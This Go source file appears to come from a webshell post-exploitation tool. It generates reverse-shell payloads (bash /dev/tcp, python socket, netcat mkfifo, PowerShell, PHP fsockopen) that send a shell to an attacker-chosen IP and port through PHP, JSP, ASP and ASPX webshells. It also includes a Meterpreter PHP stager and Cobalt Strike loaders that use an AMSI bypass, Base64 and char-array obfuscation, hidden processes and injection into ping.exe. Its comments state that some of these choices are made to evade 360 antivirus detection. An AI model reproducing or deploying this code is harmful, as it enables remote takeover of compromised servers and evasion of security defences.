				rm + "[CSL]::Run($b)\n"
		case CSLoaderInject:
			// 宿主进程直接用 ping.exe（不经 cmd.exe），减少“WebShell/脚本宿主拉起 cmd”命中。
			display = header +
				"Add-Type -TypeDefinition " + psSingleQuote(csLoaderInject) + "\n" +
				"$h=Start-Process -FilePath 'ping.exe' -ArgumentList '-n 86400 127.0.0.1' -WindowStyle Hidden -PassThru\n" +
				"Start-Sleep -Milliseconds 300\n" +
				"[CSI]::Run($h.Id,$b)\n" +
				rm
		case CSLoaderPSObf:
			// C# 源码 Base64 隐藏；Add-Type 与 R 方法用字符数组拼接后反射调用，
			// 避免脚本出现明文敏感字符串。AMSI 绕过失败不阻断。
			csB64 := base64.StdEncoding.EncodeToString([]byte(csLoaderObf))
			display = header + csAmsiBypass +
				"$s=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('" + csB64 + "'))\n" +
				"$n=[string]::Join('',[char[]](65,100,100,45,84,121,112,101))\n" +
				"$t=@(& $n -TypeDefinition $s -PassThru)[0]\n" +
				"$m=$t.GetMethod([string]::Join('',[char[]](82)))\n" +
				rm + "$m.Invoke($null,@(,$b))\n"
		}
	}
	plan.Loader = loaderID
	plan.Script = display
	if loaderID == CSLoaderExe {
		if aspCard {
			// ASP 直接由 WScript.Shell 启动 Loader.exe（不经 cmd /c start /b）。
			plan.Command = fmt.Sprintf(`"%s" "%s"`, exeCmd, binCmd)
			plan.Payload = aspDirectRunExe(exeCmd, binCmd)
			return plan, ""
		}
		launch := fmt.Sprintf(`start "" /b "%s" "%s" >nul 2>&1`, exeCmd, binCmd)
		plan.Command = launch
		plan.Payload = command.Payload(card, launch, command.BuildOptions{ExecFunc: card.AvailableExecFunc})
		return plan, ""
	}
	psCmd := "powershell.exe -NoP -NonI -W Hidden -Exec Bypass -EncodedCommand " + utf16LEBase64(display)
	if aspCard {
		// Classic ASP 直接由 WScript.Shell.Run 启动 PowerShell（不套 cmd /c start /b），
		// 避开 360 对“WebShell → cmd → PowerShell/start”链路的拦截。
		plan.Command = psCmd
		plan.Payload = aspDirectRunPS(psCmd)
		return plan, ""
	}
	// 其他语言仍用 start /b 后台启动，避免 WebShell 请求等待驻留进程。
	launch := `start "" /b ` + psCmd + ` >nul 2>&1`
	plan.Command = launch
	plan.Payload = command.Payload(card, launch, command.BuildOptions{ExecFunc: card.AvailableExecFunc})
	return plan, ""
}

// aspDirectRunPS 生成 Classic ASP 直接启动后台进程的 VBScript（WScript.Shell.Run，
// bWaitOnReturn=False 立即返回，不经过 cmd /c start）。
func aspDirectRunPS(cmd string) string {
	return "Response.CodePage = 936\n" +
		"Dim xsh\n" +
		"Set xsh = CreateObject(\"WScript.Shell\")\n" +
		"xsh.Run \"" + cmd + "\", 0, False\n" +
		"Response.Write \"\"\n"
}

// aspDirectRunExe 生成 Classic ASP 直接启动 Loader.exe 的 VBScript（路径加引号，避免空格/中文路径问题）。
func aspDirectRunExe(exePath, binPath string) string {
	return "Response.CodePage = 936\n" +
		"Dim xsh, xcmd\n" +
		"Set xsh = CreateObject(\"WScript.Shell\")\n" +
		"xcmd = Chr(34) & \"" + exePath + "\" & Chr(34) & \" \" & Chr(34) & \"" + binPath + "\" & Chr(34)\n" +
		"xsh.Run xcmd, 0, False\n" +
		"Response.Write \"\"\n"
}

// Preview 生成 payload 文本（不发送）；errMsg 非空为不支持组合。
func Preview(webshellType, category, method string, methodIndex *int, ip string, port int, isWindows bool) (payload string, errMsg string) {
	return PreviewWithEncryptor("", webshellType, category, method, methodIndex, ip, port, isWindows)
}

// PreviewWithEncryptor 与 Preview 相同，但按卡片加密器选择执行器池路径。
func PreviewWithEncryptor(encryptor, webshellType, category, method string, methodIndex *int, ip string, port int, isWindows bool) (payload string, errMsg string) {
	wsType := strings.ToUpper(strings.TrimSpace(webshellType))
	cat := strings.ToLower(strings.TrimSpace(category))
	if cat == "" {
		cat = "normal"
	}
	switch cat {
	case "normal":
		return buildNormal(encryptor, wsType, method, ip, port, isWindows)
	case "msf":
		if wsType == "PHP" {
			phpCode := msfMeterpreterPHP(ip, port)
			return "eval(base64_decode('" + base64.StdEncoding.EncodeToString([]byte(phpCode)) + "'));", ""
		}
		// 非 PHP 卡片：生成与 MSF multi/handler(shell_reverse_tcp) 兼容的原生反向命令，
		// 用该语言自己的执行通道下发（JSP Runtime / ASPX Process 等）。
		m := "bash"
		if isWindows {
			m = "powershell"
		}
		payload, errMsg := buildNormal(encryptor, wsType, m, ip, port, isWindows)
		if errMsg != "" {
			return "", errMsg
		}
		return payload, ""
	case "cs":
		return "", "CS 上线请通过 CS Shellcode 流程发送"
	case "obfuscated":
		if methodIndex == nil || *methodIndex < 0 {
			return "", "混淆反弹需要选择方法"
		}
		m := strings.ToLower(strings.TrimSpace(method))
		if m == "" {
			if isWindows {
				m = "windows"
			} else {
				m = "linux"
			}
		}
		var osCmd string
		if m == "linux" {
			if *methodIndex >= len(LinuxMethods()) {
				return "", "方法索引越界"
			}
			osCmd = LinuxPayload(*methodIndex, ip, port)
		} else {
			if *methodIndex >= len(WindowsMethods()) {
				return "", "方法索引越界"
			}
			osCmd = WindowsPayload(*methodIndex, ip, port)
		}
		return wrapOSCommand(encryptor, wsType, osCmd, m == "windows")
	}
	return "", "未知类别: " + category
}

func buildNormal(encryptor, wsType, method string, ip string, port int, isWindows bool) (string, string) {
	m := strings.ToLower(strings.TrimSpace(method))
	if m == "" {
		if isWindows {
			m = "powershell"
		} else {
			m = "bash"
		}
	}
	if m == "bash" && isWindows {
		return "", "bash 反弹仅支持 Linux 目标"
	}
	if m == "powershell" && !isWindows {
		return "", "powershell 反弹仅支持 Windows 目标"
	}
	switch wsType {
	case "PHP":
		if p := phpPayload(m, ip, port, isWindows); p != "" {
			return p, ""
		}
	case "JSP":
		if cmd := osCommand(m, ip, port, isWindows); cmd != "" {
			if jpsexec.IsMode(encryptor) {
				w := "0"
				if isWindows {
					w = "1"
				}
				return jpsexec.Call(jpsexec.OpCmd, cmd, w, "1"), ""
			}
			return jspExecSnippet(cmd, isWindows), ""
		}
	case "ASP", "ASPX", "ASHX", "ASMX":
		cmd := osCommand(m, ip, port, true)
		if cmd == "" {
			return "", "该组合不支持"
		}
		if wsType != "ASP" && jpsexec.IsDotNetMode(encryptor) {
			return jpsexec.CallDotNet(jpsexec.OpCmd, cmd, "1", "1"), ""
		}
		if wsType == "ASP" {
			return wrapAspCmd(cmd), ""
		}
		return wrapAspxCmd(cmd), ""
	}
	return "", "当前组合暂不支持: " + wsType + " + normal/" + m
}

const phpKeepAlive = "ignore_user_abort(true);set_time_limit(0);"

func phpPayload(rsType, ip string, port int, isWindows bool) string {
	switch rsType {
	case "php":
		if isWindows {
			return phpKeepAlive +
				`$s=fsockopen("` + ip + `",` + itoa(port) + `);if(!$s){exit;}` +
				`$d=array(0=>array("pipe","r"),1=>array("pipe","w"),2=>array("pipe","w"));` +
				`$p=proc_open("cmd.exe",$d,$pipes);while(!feof($s)){$c=fgets($s);fwrite($pipes[0],$c);` +
				`$o=stream_get_contents($pipes[1]);if($o!==false&&$o!=='')fwrite($s,$o);}proc_close($p);`
		}
		return phpKeepAlive +
			`$s=fsockopen("` + ip + `",` + itoa(port) + `);if(!$s){exit;}` +
			`$p=proc_open("/bin/sh -i",array(0=>$s,1=>$s,2=>$s),$pipes);proc_close($p);`
	case "bash":
		return phpKeepAlive +
			`$s=fsockopen("` + ip + `",` + itoa(port) + `);if(!$s){exit;}` +
			`$p=proc_open("bash -i",array(0=>$s,1=>$s,2=>$s),$pipes);proc_close($p);`
	case "python":
		cmd := osCommand("python", ip, port, isWindows)
		return `@system("` + strings.ReplaceAll(cmd, `"`, `\"`) + ` >/dev/null 2>&1 &");`
	case "nc":
		if isWindows {
			return `@system("start /b nc.exe ` + ip + ` ` + itoa(port) + ` -e cmd.exe >nul 2>&1");`
		}
		return `@system("rm -f /tmp/.f;mkfifo /tmp/.f;cat /tmp/.f|/bin/sh -i 2>&1|nc ` + ip + ` ` + itoa(port) + ` >/tmp/.f &");`
	case "powershell":
		cmd := osCommand("powershell", ip, port, true)
		return `@system("start /b ` + strings.ReplaceAll(cmd, `"`, `\"`) + ` >nul 2>&1");`
	}
	return ""
}

func osCommand(rsType, ip string, port int, isWindows bool) string {
	switch rsType {
	case "bash":
		return fmt.Sprintf("bash -i >& /dev/tcp/%s/%d 0>&1", ip, port)
	case "python":
		return fmt.Sprintf(`python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("%s",%d));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])';`, ip, port)
	case "nc":
		if isWindows {
			return fmt.Sprintf("nc.exe %s %d -e cmd.exe", ip, port)
		}
		return fmt.Sprintf("rm -f /tmp/.f;mkfifo /tmp/.f;cat /tmp/.f|/bin/sh -i 2>&1|nc %s %d >/tmp/.f", ip, port)
	case "powershell":
		return strings.TrimPrefix(psPayload(ip, port), "")
	case "php":
		if isWindows {
			return fmt.Sprintf(`php -r "$s=fsockopen('%s',%d);exec('cmd.exe');"`, ip, port)
		}
		return fmt.Sprintf(`php -r '$s=fsockopen("%s",%d);exec("/bin/sh -i <&3 >&3 2>&3");'`, ip, port)
	}
	return ""
}

func wrapOSCommand(encryptor, wsType, osCmd string, isWindows bool) (string, string) {
	switch wsType {
	case "PHP":
		devNull := " >/dev/null 2>&1 &"
		prefix := ""
		if isWindows {
			devNull = " >nul 2>&1"
			prefix = "cmd /c "
		}
		return `@system("` + prefix + strings.ReplaceAll(osCmd, `"`, `\"`) + devNull + `");`, ""
	case "JSP":
		if jpsexec.IsMode(encryptor) {
			w := "0"
			if isWindows {
				w = "1"
			}
			return jpsexec.Call(jpsexec.OpCmd, osCmd, w, "1"), ""
		}
		return jspExecSnippet(osCmd, isWindows), ""
	case "ASP", "ASPX":
		if !isWindows {
			return "", "ASP/ASPX 仅支持 Windows 目标"
		}
		if wsType != "ASP" && jpsexec.IsDotNetMode(encryptor) {
			return jpsexec.CallDotNet(jpsexec.OpCmd, osCmd, "1", "1"), ""
		}
		if wsType == "ASP" {
			return wrapAspCmd(osCmd), ""
		}
		return wrapAspxCmd(osCmd), ""
	}
	return "", "当前 webshell 类型不支持混淆包装"
}

func jspExecSnippet(osCmd string, isWindows bool) string {
	var args []string
	if isWindows {
		args = []string{"cmd.exe", "/c", osCmd}
	} else {
		args = []string{"/bin/sh", "-c", osCmd}
	}
	quoted := make([]string, len(args))
	for i, a := range args {
		quoted[i] = `"` + strings.NewReplacer(`\`, `\\`, `"`, `\"`).Replace(a) + `"`
	}
	arr := "new String[]{" + strings.Join(quoted, ",") + "}"
	return "try{Process p=Runtime.getRuntime().exec(" + arr + ");" +
		"java.io.InputStream is=p.getInputStream();java.io.InputStream es=p.getErrorStream();" +
		"int a;while((a=is.read())!=-1)out.print((char)a);while((a=es.read())!=-1)out.print((char)a);" +
		"p.waitFor();}catch(Exception e){out.print(e);}"
}

func wrapAspCmd(cmd string) string {
	escaped := strings.ReplaceAll(cmd, `"`, `""`)
	return `Set o=CreateObject("WScript.Shell"):Set e=o.Exec("cmd /c ` + escaped + `"):Response.Write e.StdOut.ReadAll()`
}

func wrapAspxCmd(cmd string) string {
	escaped := strings.NewReplacer(`\`, `\\`, `"`, `\"`).Replace(cmd)
	return `System.Diagnostics.Process p=new System.Diagnostics.Process();` +
		`p.StartInfo.FileName="cmd.exe";p.StartInfo.Arguments="/c ` + escaped + `";` +
		`p.StartInfo.RedirectStandardOutput=true;p.StartInfo.UseShellExecute=false;p.Start();` +
		`Response.Write(p.StandardOutput.ReadToEnd());`
}

func msfMeterpreterPHP(ip string, port int) string {
	return "/* PHP payload */\nerror_reporting(0);\n" +
		"$ip = '" + ip + "';\n$port = " + itoa(port) + ";\n" +
		"if (($f = 'stream_socket_client') && is_callable($f)) {\n    $s = $f(\"tcp://{$ip}:{$port}\");\n    $s_type = 'stream';\n" +
		"} elseif (($f = 'fsockopen') && is_callable($f)) {\n    $s = $f($ip, $port);\n    $s_type = 'stream';\n" +
		"} else {\n    $s = null;\n    $s_type = 'socket';\n}\nif (!$s) { die(); }\n" +
		"switch ($s_type) {\ncase 'stream': $len = fread($s, 4); break;\ncase 'socket': $len = socket_read($s, 4); break;\n}\n" +
		"if (!$len) { die(); }\n$a = unpack(\"Nlen\", $len);\n$len = $a['len'];\n$b = '';\n" +
		"while (strlen($b) < $len) {\n    switch ($s_type) {\n    case 'stream': $b .= fread($s, $len - strlen($b)); break;\n    case 'socket': $b .= socket_read($s, $len - strlen($b)); break;\n    }\n}\n" +
		"$GLOBALS['msgsock'] = $s;\n$GLOBALS['msgsock_type'] = $s_type;\n" +
		"if (extension_loaded('suhosin') && ini_get('suhosin.executor.disable_eval')) {\n    $suhosin_bypass = create_function('$a', 'eval(base64_decode($a));');\n    $suhosin_bypass($b);\n} else {\n    eval($b);\n}\ndie();\n"
}

func itoa(v int) string { return fmt.Sprintf("%d", v) }
